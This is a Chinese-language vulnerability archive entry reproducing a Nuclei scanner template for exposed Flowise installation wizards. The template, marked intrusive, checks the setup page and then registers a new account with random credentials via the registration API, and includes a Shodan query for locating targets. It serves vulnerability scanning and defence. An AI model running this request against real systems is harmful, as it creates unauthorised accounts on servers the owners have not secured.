---
title: 'flowise-installer: Flowise Installation Wizard - Exposure'
cve: ''
severity: 高危
type: ''
vendor: flowise
product: flowise installer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/installer/flowise-installer.yaml
biupoc_url: https://poc.biu.life/ti/95F5dqtzh76SuPzPYXrSGCw1hi4YXsv0oEurJb86JZXB2iwgnK1rLJ_vRhRJ-_b3nQNDDDkU33O8K3EZgiVMUpMVpIXQN41u
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/installer/flowise-installer.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.9
- https://s4e.io/tools/flowise-installation-wizard-exposure-scanner
- https://cve.imfht.com/poc_detail/e6e5279bfc4a4604702cead12e6745ef2b0da5d2
- https://github.com/projectdiscovery/nuclei-templates
---

# flowise-installer: Flowise Installation Wizard - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/95F5dqtzh76SuPzPYXrSGCw1hi4YXsv0oEurJb86JZXB2iwgnK1rLJ_vRhRJ-_b3nQNDDDkU33O8K3EZgiVMUpMVpIXQN41u) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：flowise installer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Flowise Installation Wizard is susceptible to the Installation page exposure due to misconfiguration

## PoC

```yaml
id: flowise-installer

info:
  name: Flowise Installation Wizard - Exposure
  author: pussycat0x
  severity: high
  description: |
    Flowise Installation Wizard is susceptible to the Installation page exposure due to misconfiguration
  metadata:
    verified: true
    shodan-query: http.title:"Flowise - Build AI Agents, Visually"
  tags: misconfig,exposure,install,flowise,intrusive,vuln,ai

variables:
  name: "{{to_lower(rand_text_alpha(5))}}"
  password: "{{rand_text_alphanumeric(12)}}"
  email: "{{randstr}}@{{rand_base(5)}}.com"

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/organization-setup"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "Flowise - Build AI Agents, Visually")'
          - 'status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        POST /api/v1/account/register HTTP/1.1
        Host: {{Hostname}}

        {"user":{"name":"{{name}}","email":"{{email}}","type":"pro","credential":"{{password}}"}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"{{name}}","{{email}}","organization")'
          - 'status_code == 201'
        condition: and
# digest: 4b0a004830460221008b918ed26527adb5aafffbdacaa65f5066b6907695f84d3cea2a3c86c3748b1a022100816cd0a3fe90bf0f7756b6c382f635ba2f1ea6328689e3dda32601500146f0ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flowise-installer-flowise-installation-wizard-exposure.yaml`](../../pocs/2025/2025_flowise-installer-flowise-installation-wizard-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/installer/flowise-installer.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.9
- https://s4e.io/tools/flowise-installation-wizard-exposure-scanner
- https://cve.imfht.com/poc_detail/e6e5279bfc4a4604702cead12e6745ef2b0da5d2
- https://github.com/projectdiscovery/nuclei-templates
